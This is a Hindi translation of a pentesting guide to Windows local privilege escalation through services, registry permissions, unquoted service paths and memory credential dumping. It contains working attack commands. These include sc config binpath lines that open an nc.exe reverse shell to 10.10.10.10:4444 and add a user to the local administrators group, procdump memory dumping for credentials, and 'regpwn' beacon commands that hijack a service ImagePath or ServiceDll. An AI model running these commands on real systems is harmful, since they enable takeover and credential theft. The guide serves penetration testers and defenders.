ऐसे पढ़ने योग्य ASP.NET हैंडलर के लिए, जो सहायक प्रक्रिया शुरू करता है, अनुरोध से प्राप्त किसी भी मान को प्रमाणीकरण, डिक्रिप्शन, सत्यापन और कमांड निर्माण के दौरान ट्रेस करें। जो हैंडलर डिकोड किए गए टोकन को `ProcessStartInfo("cmd", "/c ...")` में जोड़ता है, वह शेल मेटाकैरेक्टरों को कमांड बदलने की अनुमति दे सकता है; [Microsoft, `cmd` के विशेष वर्णों का दस्तावेज़ीकरण करता है](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd)। पुष्टि करें कि कोई अविश्वसनीय कॉलर वास्तव में डिकोड किए गए मान को प्रभावित कर सकता है और हैंडलर तक पहुँच सकता है; फिर प्रभावी एप्लिकेशन-पूल या प्रतिरूपित पहचान और चाइल्ड प्रोसेस की पहचान निर्धारित करें। पढ़ने योग्य स्रोत-पंक्ति, लोकलहोस्ट लिसनर या टोकन-फ़ॉर्मैट की कमजोरी—इनमें से कोई भी अकेले विशेषाधिकार प्राप्त कमांड निष्पादन सिद्ध नहीं करता। निष्क्रिय गणना के दौरान जाली अनुरोध भेजे बिना या सहायक प्रोग्राम चलाए बिना स्रोत और पूल कॉन्फ़िगरेशन की समीक्षा करें।

Windows पर PHP सेवा के लिए, अनुरोध द्वारा नियंत्रित पथ जिसे [`include` या `require`](https://www.php.net/manual/en/function.include.php) को दिया जाता है, कम विशेषाधिकार वाले उपयोगकर्ता द्वारा लिखी जा सकने वाली PHP फ़ाइल का मूल्यांकन वर्कर की पहचान के अंतर्गत कर सकता है। पुष्टि करें कि अनुरोध उस कथन तक पहुँच सकता है, हल किया गया पथ ऐसी फ़ाइल को इंगित करता है जिसे कम विशेषाधिकार वाला उपयोगकर्ता संशोधित कर सकता है और वर्कर पढ़ सकता है, लागू PHP पथ प्रतिबंध include की अनुमति देते हैं, और वर्कर वास्तव में उच्च विशेषाधिकारों के साथ चलता है। केवल लूपबैक लिसनर या लिखी जा सकने वाली फ़ाइल इस श्रृंखला को स्थापित नहीं करती; निष्क्रिय गणना के दौरान एंडपॉइंट को कॉल किए बिना स्रोत, सेवा पहचान और फ़ाइल ACL की जाँच करें।

### <span class="translation-source-anchor" id="memory-password-mining"></span>मेमोरी से पासवर्ड निकालना

आप Sysinternals के **procdump** का उपयोग करके चल रही प्रक्रिया का मेमोरी डंप बना सकते हैं। FTP जैसी सेवाओं के **क्रेडेंशियल मेमोरी में स्पष्ट-पाठ में होते हैं**; मेमोरी डंप करके क्रेडेंशियल पढ़ने का प्रयास करें।

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>असुरक्षित GUI ऐप्स

**SYSTEM के रूप में चलने वाले एप्लिकेशन किसी उपयोगकर्ता को CMD शुरू करने या डायरेक्टरी ब्राउज़ करने की अनुमति दे सकते हैं।**

उदाहरण: "Windows Help and Support" (Windows + F1), "command prompt" खोजें, "Click to open Command Prompt" पर क्लिक करें

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>विशेषाधिकार प्राप्त प्रोजेक्ट-फ़ाइल आयात

ऐसा एप्लिकेशन जो कम-विशेषाधिकार वाले उपयोगकर्ता द्वारा लिखी जा सकने वाली ड्रॉप डायरेक्टरी से प्रोजेक्ट अपने-आप खोलता है, आयातकर्ता के खाते के अंतर्गत इनपुट ट्रस्ट सीमा पार करता है। **सटीक लिखने योग्य पथ**, उसे खोलने वाली प्रक्रिया या टास्क, उसकी प्रभावी पहचान और पार्सर बिल्ड की समीक्षा करें। एक [ऐतिहासिक Ghidra प्रोजेक्ट खोलने/पुनर्स्थापित करने की समस्या](https://github.com/NationalSecurityAgency/ghidra/issues/71) के कारण प्रोजेक्ट मेटाडेटा में XML बाहरी इकाइयाँ स्वीकार की जा सकती थीं; यदि [आउटबाउंड SMB और NTLM नीति](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) इसकी अनुमति देती है, तो Windows पर नेटवर्क इकाई आयातकर्ता खाते से प्रमाणीकरण करवा सकती थी। यह क्रेडेंशियल उजागर होने की संभावना का संकेत है, न कि तत्काल प्रशासक पहुँच का: प्रतिक्रिया को किसी अलग अधिकृत या असुरक्षित पथ के ज़रिए उपयोग किया जा सकना चाहिए, और मौजूदा बिल्ड का आकलन उनकी वास्तविक पैच स्थिति के आधार पर किया जाना चाहिए। निष्क्रिय गणना के दौरान कोई विशेष रूप से तैयार किया गया प्रोजेक्ट न खोलें; आयात कार्यप्रवाह और ACL की जाँच करें।

## <span class="translation-source-anchor" id="services"></span>सेवाएँ

Service Control Manager (SCM) ऑब्जेक्ट का [`SC_MANAGER_CREATE_SERVICE` अधिकार](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights), किसी मौजूदा सेवा के अधिकारों से अलग होता है। उस अधिकार के लिए केवल-पढ़ने वाले [`OpenSCManager` पहुँच अनुरोध](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) का सफल होना समीक्षा के लिए एक संकेत है, इस बात का प्रमाण नहीं कि नई सेवा चल सकती है। [`CreateService` एक हैंडल लौटाता है](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew), जिसमें निर्माण के समय माँगी गई सेवा पहुँच होती है; बाद में सेवा को फिर से खोलने पर अलग पहुँच जाँच होती है और यह विफल हो सकती है, भले ही मूल हैंडल का उपयोग किया जा सकता हो। प्रभावी स्थानीय या दूरस्थ टोकन, दिए गए हैंडल अधिकार, सेवा खाता, स्टार्ट नीति और निष्पादन योग्य फ़ाइल का पथ अलग-अलग सत्यापित करें। निष्क्रिय गणना के दौरान सेवा न बनाएँ और न शुरू करें।

दूरस्थ सेवा-स्थापना पथ के लिए, उन SCM अधिकारों का लक्ष्य पर ऐसे शेयर से मिलान करें जिस पर **उसी नेटवर्क लॉगऑन** को लिखने की अनुमति हो, उसके अंतर्निहित NTFS ACL से, और उस स्थानीय निष्पादन योग्य फ़ाइल के पथ से जिसे सेवा खाता चला सकता हो। यदि असामान्य रूप से व्यापक SCM अधिकार और फ़ाइल रखने का पथ—दोनों मौजूद हों, तो गैर-प्रशासक खाता यह सीमा पार कर सकता है; एडमिनिस्ट्रेटिव शेयर अनिवार्य शर्त नहीं है। केवल शेयर पर लिखने की पहुँच, या केवल SCM में सेवा बनाने का संकेत, यह साबित नहीं करता कि नई सेवा उच्चतर पहचान के अंतर्गत शुरू हो सकती है।

कोई मौजूदा सेवा स्टार्टअप, शटडाउन या किसी अन्य जीवनचक्र घटना पर सहायक निष्पादन योग्य फ़ाइल चला सकती है, भले ही वह फ़ाइल उसके `ImagePath` में मौजूद न हो। यदि सहायक फ़ाइल का नाम किसी ऐसे डायरेक्टरी में खोजा जाता है जिस पर कम-विशेषाधिकार वाले उपयोगकर्ता को लिखने की अनुमति हो, और सेवा उच्चतर पहचान के अंतर्गत चलती हो, तो अनुपस्थित सहायक फ़ाइल को सशर्त रूप से प्रतिस्थापन के लिए इस्तेमाल किया जा सकता है। **वास्तविक सेवा कोड या दस्तावेज़ीकृत सहायक फ़ाइल चलाने की प्रक्रिया**, हल किया गया निष्पादन योग्य फ़ाइल पथ और खोज क्रम, डायरेक्टरी बनाने के अधिकार, सेवा की पहचान और उपलब्ध जीवनचक्र ट्रिगर की पुष्टि करें। सेवा डायरेक्टरी में लिखने की अनुमति होना या केवल किसी फ़ाइल का अनुपस्थित होना यह साबित नहीं करता कि सेवा उस फ़ाइल को लोड करेगी; निष्क्रिय समीक्षा के दौरान सेवा शुरू या बंद नहीं करनी चाहिए।

किसी मौजूदा सेवा के लिए, [`SERVICE_START` के माध्यम से `StartService` को आर्ग्युमेंट दिए जा सकते हैं](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); यह [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) से अलग है। सेवा के कोड या दस्तावेज़ीकृत इंटरफ़ेस की समीक्षा करें, इससे पहले कि स्टार्ट एक्सेस को केवल नियंत्रण-अधिकार से अधिक मानें। यदि यह कॉलर द्वारा चुने गए आर्ग्युमेंट को लॉग या एक्सपोर्ट पथ के रूप में इस्तेमाल करती है, तो सेवा की पहचान, आर्ग्युमेंट से लिखने तक के सटीक प्रवाह, पथ प्रतिबंधों और **बनाई गई फ़ाइल** की अनुमतियों की पुष्टि करें। किसी संरक्षित डायरेक्टरी में लिखना तभी विशेषाधिकार-वृद्धि का कारण बन सकता है, जब कोई अलग विशेषाधिकार-प्राप्त उपभोक्ता या लोडर उस फ़ाइल को स्वीकार करे; केवल लिखने योग्य लॉग या स्टार्ट अधिकार पर्याप्त नहीं है। निष्क्रिय इन्वेंटरी के दौरान सेवा शुरू नहीं करनी चाहिए या परीक्षण फ़ाइल नहीं बनानी चाहिए।

NSClient++ मॉनिटरिंग एजेंट के लिए, पढ़ी जा सकने वाली `nsclient.ini` फ़ाइल **कॉन्फ़िगरेशन समीक्षा का सुराग** है: इसमें वेब क्रेडेंशियल हो सकते हैं, जबकि `boot.ini` कॉन्फ़िगरेशन को किसी दूसरी जगह पर रीडायरेक्ट कर सकती है। वास्तविक सेवा खाते, WEB लिसनर और एक्सेस नीति की जाँच करें, और यह भी कि प्रमाणित भूमिका सेटिंग या स्क्रिप्ट बदल सकती है या नहीं। विशेषाधिकार-प्राप्त निष्पादन के लिए अतिरिक्त रूप से `CheckExternalScripts` (या कोई अन्य सक्षम निष्पादन पथ), कमांड पंजीकृत करने या संशोधित करने का प्रभावी अधिकार, और सेवा पहचान के अंतर्गत उसे चलाने वाला ट्रिगर आवश्यक है। केवल लूपबैक पर सुनने वाला लिसनर भी किसी स्थानीय उपयोगकर्ता के लिए पहुँच योग्य हो सकता है, लेकिन केवल फ़ाइल पथ, पासवर्ड या लिसनर से उन अधिकारों की पुष्टि नहीं होती। निष्क्रिय गणना के दौरान रहस्यों को दिखाए या वेब API को कॉल किए बिना मेटाडेटा और अनुमतियों की समीक्षा करें। [NSClient++ फ़ाइल लेआउट](https://nsclient.org/docs/concepts/file-layout/), [वेब और स्क्रिप्ट सुरक्षा मार्गदर्शन](https://nsclient.org/docs/setup/securing/), और [बाहरी स्क्रिप्ट कॉन्फ़िगरेशन](https://nsclient.org/docs/reference/check/CheckExternalScripts/) देखें।

जिस सेवा का `ImagePath` `nssm.exe` हो, उसके लिए सेवा का वास्तविक रन-ऐज़ खाता और उसका `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application` मान जाँचें: [NSSM चाइल्ड एप्लिकेशन को वहाँ संग्रहीत करता है](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), जबकि `AppDirectory` उसकी कॉन्फ़िगर की गई कार्यशील डायरेक्टरी है। रैपर की अनुमतियों को सेवा की पूरी सुरक्षा-सीमा मानने से पहले चाइल्ड एक्ज़ीक्यूटेबल और उसकी पैरेंट-डायरेक्टरी के ACL जाँचें। उस चाइल्ड द्वारा उजागर किया गया स्थानीय WCF या SOAP एंडपॉइंट समीक्षा का एक अलग सुराग है: पुष्टि करें कि कम विशेषाधिकार वाला उपयोगकर्ता लिसनर तक पहुँच सकता है, सटीक ऑपरेशन उसका इनपुट स्वीकार करता है, और सेवा चाइल्ड उच्चतर पहचान के अंतर्गत असुरक्षित ऑपरेशन निष्पादित करता है। केवल सेवा खाता, एंडपॉइंट URL या लिखने योग्य पथ विशेषाधिकार-वृद्धि साबित नहीं करता; निष्क्रिय गणना के दौरान सेवा ऑपरेशन कॉल करने से बचें।

कस्टम WCF ऑपरेशन के लिए, कॉलर-नियंत्रित स्ट्रिंग को किसी भी PowerShell रनस्पेस तक ट्रेस करें। [`Pipeline.Commands.AddScript`](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), और [`Pipeline.Invoke`](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke)। [`netTcpBinding`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) क्लाइंट को प्रमाणित करता है, लेकिन उस **विशिष्ट** ऑपरेशन को कॉल करने की अनुमति और रनस्पेस की प्रभावी पहचान की अलग-अलग जाँच करनी चाहिए। कम विशेषाधिकार वाले कॉलर के इनपुट से उच्चतर सेवा पहचान के अंतर्गत `AddScript` तक पहुँचने वाला रास्ता कोड-निष्पादन की सुरक्षा-सीमा है; केवल सुनता हुआ पोर्ट, प्रमाणित क्लाइंट या किसी असंबंधित असेंबली में अप्रयुक्त मेथड इसका प्रमाण नहीं है। गणना के दौरान एंडपॉइंट को कॉल किए बिना तैनात सेवा, कॉन्ट्रैक्ट, प्राधिकरण और इम्पर्सोनेशन सेटिंग्स की स्थिर रूप से समीक्षा करें।

सेवा ट्रिगर Windows को कुछ स्थितियाँ होने पर सेवा शुरू करने देते हैं (नामित पाइप/RPC एंडपॉइंट गतिविधि, ETW इवेंट, IP उपलब्धता, डिवाइस का जुड़ना, GPO रिफ़्रेश आदि)। SERVICE_START अधिकार न होने पर भी, अक्सर उनके ट्रिगर सक्रिय करके विशेषाधिकार-प्राप्त सेवाएँ शुरू की जा सकती हैं। गणना और सक्रियण की तकनीकें यहाँ देखें:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Visual Studio डायग्नोस्टिक कलेक्टर सेवा

C/C++ टूलिंग वाले Visual Studio इंस्टॉलेशन में `VSStandardCollectorService150` शामिल हो सकता है, जो `LocalSystem` के रूप में चलने के लिए कॉन्फ़िगर की गई एक डायग्नोस्टिक सेवा है। [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) में सेवा के DACL रीसेट को रीडायरेक्ट करने के लिए जंक्शन और ऑब्जेक्ट-मैनेजर-लिंक रेस का इस्तेमाल किया गया था। दिखाए गए विशेषाधिकार-वृद्धि के लिए उपयोग योग्य Visual Studio Setup WMI Provider MSI रिपेयर पथ और उसका `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe` लक्ष्य भी आवश्यक था। इस घटक को जनवरी 2024 में ठीक किया गया।

निष्क्रिय प्रारंभिक जाँच के लिए, केवल उस सेवा का खाता और बाइनरी पथ देखें, जाँचें कि Setup WMI कंपाइलर पथ मौजूद है या नहीं, और इंस्टॉल किए गए घटक का पैच स्टेटस सत्यापित करें। केवल सेवा प्रविष्टि, Visual Studio उत्पाद संस्करण या कंपाइलर फ़ाइल से यह साबित नहीं होता कि होस्ट असुरक्षित है। निरीक्षण के लिए सेवा शुरू करने या रिपेयर चलाने की ज़रूरत नहीं है।

सेवाओं की सूची प्राप्त करें:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>अनुमतियाँ

किसी सेवा की जानकारी प्राप्त करने के लिए **sc** का उपयोग कर सकते हैं

```bash
sc qc <service_name>
```

हर सेवा के लिए आवश्यक विशेषाधिकार स्तर की जाँच करने हेतु _Sysinternals_ से बाइनरी **accesschk** रखने की अनुशंसा की जाती है।

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

यह जाँचने की अनुशंसा की जाती है कि क्या "Authenticated Users" किसी सेवा में संशोधन कर सकते हैं:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[आप यहाँ से XP के लिए accesschk.exe डाउनलोड कर सकते हैं](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>सेवा सक्षम करें

यदि आपको यह त्रुटि आ रही है (उदाहरण के लिए SSDPSRV के साथ):

_सिस्टम त्रुटि 1058 हुई है।_\
_सेवा शुरू नहीं की जा सकती, क्योंकि यह या तो अक्षम है या इससे जुड़े कोई सक्षम डिवाइस नहीं हैं।_

आप इसे इस तरह सक्षम कर सकते हैं

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**ध्यान दें कि (XP SP1 के लिए) upnphost सेवा काम करने के लिए SSDPSRV पर निर्भर करती है**

इस समस्या का **एक अन्य वैकल्पिक उपाय** यह चलाना है:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**सेवा बाइनरी का पथ संशोधित करें**

ऐसी स्थिति में जहाँ "Authenticated users" समूह के पास किसी सेवा पर **SERVICE_ALL_ACCESS** हो, सेवा की निष्पादन योग्य बाइनरी में संशोधन करना संभव है। संशोधन करने और निष्पादित करने के लिए **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>सेवा पुनः आरंभ करें

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

विभिन्न अनुमतियों के ज़रिए विशेषाधिकार बढ़ाए जा सकते हैं:

- **SERVICE_CHANGE_CONFIG**: सेवा बाइनरी को फिर से कॉन्फ़िगर करने की अनुमति देता है।
- **WRITE_DAC**: अनुमतियों को फिर से कॉन्फ़िगर करने की क्षमता देता है, जिससे सेवा कॉन्फ़िगरेशन बदलना संभव होता है।
- **WRITE_OWNER**: स्वामित्व प्राप्त करने और अनुमतियों को पुनः कॉन्फ़िगर करने की अनुमति देता है।
- **GENERIC_WRITE**: सेवा कॉन्फ़िगरेशन बदलने की क्षमता विरासत में मिलती है।
- **GENERIC_ALL**: सेवा कॉन्फ़िगरेशन बदलने की क्षमता भी विरासत में मिलती है।

इस भेद्यता का पता लगाने और उसका दुरुपयोग करने के लिए _exploit/windows/local/service_permissions_ का उपयोग किया जा सकता है।

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>सेवा बाइनरी की कमज़ोर अनुमतियाँ

यदि कोई सेवा **`LocalSystem`**, **`LocalService`**, **`NetworkService`** या किसी विशेषाधिकार-प्राप्त डोमेन खाते के रूप में चलती है, लेकिन **कम विशेषाधिकार वाले उपयोगकर्ता सेवा EXE या उसके पैरेंट फ़ोल्डर में बदलाव कर सकते हैं**, तो अक्सर **बाइनरी को बदलकर और सेवा को रीस्टार्ट करके** सेवा पर नियंत्रण पाया जा सकता है।

**जाँचें कि क्या आप किसी सेवा द्वारा निष्पादित बाइनरी को संशोधित कर सकते हैं** या उस फ़ोल्डर पर आपके पास **लिखने की अनुमतियाँ** हैं जहाँ बाइनरी स्थित है ([**DLL हाइजैकिंग**](dll-hijacking/index.html))।\
आप **wmic** (system32 में नहीं) का उपयोग करके सेवा द्वारा चलाए जाने वाले सभी बाइनरी की जानकारी प्राप्त कर सकते हैं और **icacls** से अपनी अनुमतियाँ जाँच सकते हैं:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

आप **sc** और **icacls** का भी उपयोग कर सकते हैं:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

**`Everyone`**, **`BUILTIN\Users`** या **`Authenticated Users`** को दी गई ख़तरनाक ACL अनुमतियाँ देखें, ख़ासकर **`(F)`**, **`(M)`**, या सेवा निष्पादन योग्य फ़ाइल पर अथवा उसे रखने वाली डायरेक्टरी पर **`(W)`** की अनुमति देखें। दुरुपयोग का एक व्यावहारिक तरीका:<sup>[[27]](#references)</sup>

1. `sc qc <service_name>` से सेवा खाते और निष्पादन योग्य फ़ाइल के पथ की पुष्टि करें।
2. `icacls <path>` से पुष्टि करें कि बाइनरी में लिखा जा सकता है।
3. सेवा बाइनरी को पेलोड या किसी मान्य दुर्भावनापूर्ण सेवा बाइनरी से बदलें।
4. `sc stop <service_name> && sc start <service_name>` से सेवा रीस्टार्ट करें (या रीबूट/सेवा ट्रिगर होने की प्रतीक्षा करें)।

उपयोगी स्वचालित जाँचें:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> यदि सेवा सामान्य उपयोगकर्ता को इसे रीस्टार्ट करने की अनुमति नहीं देती है, तो जाँचें कि क्या यह बूट पर अपने-आप शुरू होती है, इसमें ऐसी विफलता कार्रवाई है जो इसे फिर से शुरू करती है, या इसका उपयोग करने वाले एप्लिकेशन से इसे अप्रत्यक्ष रूप से ट्रिगर किया जा सकता है।

लिखने योग्य सेवा EXE अपने चल रहे प्रोसेस द्वारा अब भी लॉक हो सकता है। यदि किसी **.NET Framework सेवा** के पास लिखने योग्य `<service>.exe.config` है, तो खराब कॉन्फ़िगरेशन के कारण अगले रीस्टार्ट पर CLR विफल हो सकता है और `Main()` चलने से पहले EXE अनलॉक हो सकता है। प्रोसेस बंद हो जाने के बाद बाइनरी को बदला जा सकता है; हालांकि, निष्पादन के लिए सेवा को बाद में फिर से शुरू करना आवश्यक है। यह [AppDomainManager कॉन्फ़िगरेशन हाइजैकिंग](dll-hijacking/index.html) का एक विकल्प है, जिसमें EXE को बदले बिना लिखने योग्य कॉन्फ़िगरेशन का उपयोग किया जाता है। बाइनरी को बदलने के लिए EXE पर लिखने की अनुमति भी आवश्यक है, और किसी प्रबंधित प्रतिस्थापन को शुरू होने के लिए वैध कॉन्फ़िगरेशन चाहिए।<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>सेवा रजिस्ट्री में बदलाव की अनुमतियाँ

आपको जाँचना चाहिए कि क्या आप किसी सेवा रजिस्ट्री में बदलाव कर सकते हैं।\
आप इस तरह किसी सेवा **रजिस्ट्री** पर अपनी **अनुमतियाँ** **जाँच** सकते हैं:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

मूल अनुमति परीक्षण इस प्रकार बताया गया था:

जाँचें कि क्या **Authenticated Users** या **NT AUTHORITY\INTERACTIVE** के पास `FullControl` अनुमतियाँ हैं। यदि ऐसा है, तो सेवा द्वारा चलाए जाने वाले बाइनरी में बदलाव किया जा सकता है।

जाँचें कि **Authenticated Users** या **NT AUTHORITY\INTERACTIVE** के पास किसी विशेष सेवा कुंजी पर लिखने योग्य रजिस्ट्री अनुमतियाँ हैं या नहीं। केवल ACL प्रविष्टि से प्रभावी पहुँच सिद्ध नहीं होती: अस्वीकृति प्रविष्टियाँ, मौजूदा टोकन और विरासत में मिली अनुमतियाँ मायने रखती हैं। रजिस्ट्री-कुंजी के अधिकार, सेवा ऑब्जेक्ट के `SERVICE_CHANGE_CONFIG` और `SERVICE_START` अधिकारों से अलग होते हैं। विशेषाधिकार बढ़ाने के लिए सेवा कॉन्फ़िगरेशन का उपयोगी फ़ील्ड, सेवा को ट्रिगर करने का तरीका और अधिक विशेषाधिकार वाली सेवा पहचान भी आवश्यक है। Microsoft के [रजिस्ट्री-कुंजी अधिकारों](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) और [सेवा पहुँच-अधिकार संदर्भ](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) देखें।

निष्पादित बाइनरी का पथ बदलने के लिए:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>रजिस्ट्री सिमलिंक रेस से मनमाने HKLM मान में लेखन (ATConfig)

Windows की कुछ सुगम्यता सुविधाएँ प्रति-उपयोगकर्ता **ATConfig** कुंजियाँ बनाती हैं, जिन्हें बाद में एक **SYSTEM** प्रक्रिया HKLM सत्र कुंजी में कॉपी करती है। रजिस्ट्री **सिम्बॉलिक लिंक रेस** उस विशेषाधिकार-प्राप्त लेखन को **किसी भी HKLM पथ** पर पुनर्निर्देशित कर सकती है, जिससे मनमाने HKLM **मान में लिखने** की क्षमता मिलती है।<sup>[[18]](#references)</sup>

कुंजी के स्थान (उदाहरण: ऑन-स्क्रीन कीबोर्ड `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` इंस्टॉल की गई सुगम्यता सुविधाओं की सूची देता है।
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` उपयोगकर्ता-नियंत्रित कॉन्फ़िगरेशन संग्रहीत करता है।
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` लॉगऑन/सुरक्षित-डेस्कटॉप संक्रमणों के दौरान बनाया जाता है और उपयोगकर्ता इसमें लिख सकता है।

दुरुपयोग का क्रम (CVE-2026-24291 / ATConfig):

1. वह **HKCU ATConfig** मान भरें जिसे आप SYSTEM से लिखवाना चाहते हैं।
2. सुरक्षित-डेस्कटॉप कॉपी को ट्रिगर करें (उदा., **LockWorkstation**), जिससे AT ब्रोकर प्रक्रिया शुरू होती है।
3. **रेस जीतने** के लिए `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml` पर **oplock** लगाएँ; oplock सक्रिय होने पर **HKLM Session ATConfig** कुंजी को किसी संरक्षित HKLM लक्ष्य की ओर निर्देशित **रजिस्ट्री लिंक** से बदलें।
4. SYSTEM पुनर्निर्देशित HKLM पथ पर हमलावर द्वारा चुना गया मान लिखता है।

मनमाने HKLM मान में लिखने की क्षमता मिलने के बाद, सेवा कॉन्फ़िगरेशन मानों को अधिलेखित करके LPE की ओर बढ़ें:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/कमांड लाइन)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

ऐसी सेवा चुनें जिसे सामान्य उपयोगकर्ता शुरू कर सके (उदा., **`msiserver`**) और लिखने के बाद उसे ट्रिगर करें। **ध्यान दें:** सार्वजनिक एक्सप्लॉइट कार्यान्वयन रेस के हिस्से के रूप में **वर्कस्टेशन लॉक करता है**।

उदाहरण टूलिंग (RegPwn BOF / स्टैंडअलोन):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Services रजिस्ट्री में AppendData/AddSubdirectory अनुमतियाँ

यदि आपके पास किसी रजिस्ट्री पर यह अनुमति है, तो इसका अर्थ है कि **आप इससे उप-रजिस्ट्री बना सकते हैं**। Windows सेवाओं के मामले में, यह **मनमाना कोड निष्पादित करने के लिए पर्याप्त है:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>बिना उद्धरण चिह्नों वाले सेवा पथ

यदि किसी निष्पादन योग्य फ़ाइल का पथ उद्धरण चिह्नों के भीतर नहीं है, तो Windows रिक्त स्थान से पहले आने वाले हर संभावित अंतिम हिस्से को निष्पादित करने की कोशिश करेगा।

उदाहरण के लिए, पथ `C:\Program Files\Some Folder\Service.exe` के लिए, Windows इन्हें निष्पादित करने की कोशिश करेगा:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

अंतर्निहित Windows सेवाओं से संबंधित पथों को छोड़कर, सभी बिना उद्धरण चिह्नों वाले सेवा पथों की सूची बनाएँ:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
